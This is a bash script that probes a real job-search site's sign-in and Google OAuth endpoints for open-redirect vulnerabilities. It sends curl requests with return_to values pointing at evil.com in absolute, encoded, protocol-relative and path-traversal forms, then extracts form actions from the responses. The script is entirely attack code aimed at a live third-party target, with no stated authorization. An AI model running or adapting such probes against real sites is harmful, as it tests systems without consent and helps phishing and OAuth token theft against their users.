#!/bin/bash
echo "=== Open Redirect Testing ==="
echo "--- return_to with external URL ---"
curl -sI 'https://au.jora.com/users/sign_in?return_to=https://evil.com' -m 10 2>/dev/null | head -10

echo ""
echo "--- return_to with encoded URL ---"
curl -sI 'https://au.jora.com/users/sign_in?return_to=%2F%2Fevil.com' -m 10 2>/dev/null | head -10

echo ""
echo "--- return_to with protocol relative ---"
curl -sI 'https://au.jora.com/users/sign_in?return_to=//evil.com' -m 10 2>/dev/null | head -10

echo ""
echo "--- return_to path traversal ---"
curl -sI 'https://au.jora.com/users/sign_in?return_to=/users/sign_up../../../evil' -m 10 2>/dev/null | head -10

echo ""
echo "=== Full login page with return_to ==="
curl -s 'https://au.jora.com/users/sign_in?return_to=https://evil.com' -m 10 2>/dev/null | grep -oP 'action="[^"]*"' | head -5

echo ""
echo "=== Sign-in form action with return_to ==="
curl -s 'https://au.jora.com/users/sign_in?return_to=https://evil.com' -m 10 2>/dev/null | grep -oP 'form[^>]*action="[^"]*"' | head -5

echo ""
echo "=== OAuth sign-in flow ==="
curl -sI 'https://au.jora.com/users/auth/google_oauth2?asp=header_sign_in' -m 10 2>/dev/null | head -15

echo ""
echo "=== OAuth with return_to ==="
curl -sI 'https://au.jora.com/users/auth/google_oauth2?return_to=https://evil.com' -m 10 2>/dev/null | head -15